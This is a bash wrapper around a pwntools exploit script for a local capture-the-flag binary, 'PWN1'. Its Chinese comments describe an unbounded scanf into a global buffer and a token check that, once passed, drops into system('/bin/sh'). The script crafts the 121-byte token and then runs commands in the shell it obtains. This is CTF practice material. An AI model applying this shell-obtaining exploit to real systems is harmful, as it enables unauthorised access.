#!/bin/bash
# PWN1 本地验证脚本：Serialization token 通过 -> system("/bin/sh") -> 本地拿 shell
cd /home/kali/ctf/PWN1
python3 <<'PYEOF'
from pwn import *
context(arch='amd64', os='linux', log_level='debug')

# buf 全局位于 0x6010c0，scanf("%s", &buf) 无长度限制读入；Serialization() 校验：
#   strlen==121 && buf[0:5]=="dead-" && buf[0x74:0x79]=="-beef"
# 通过后 main 直接调用 system("/bin/sh")（后门 gift），无需 ret2libc。
token = b"dead-" + b"A" * 111 + b"-beef"
assert len(token) == 121, "token length must be 121"

io = process('./pwn')
io.recvuntil(b'input your token: ')
# 一次性 send token + 命令，然后 shutdown(send) 给 /bin/sh 明确 EOF，避免 stdin 悬挂
io.send(token + b'\n' + b'id; echo PWNED; cat /etc/os-release | head -1\n')
io.shutdown('send')
data = io.recvall(timeout=3)
print(data.decode('latin1'))
io.close()
PYEOF
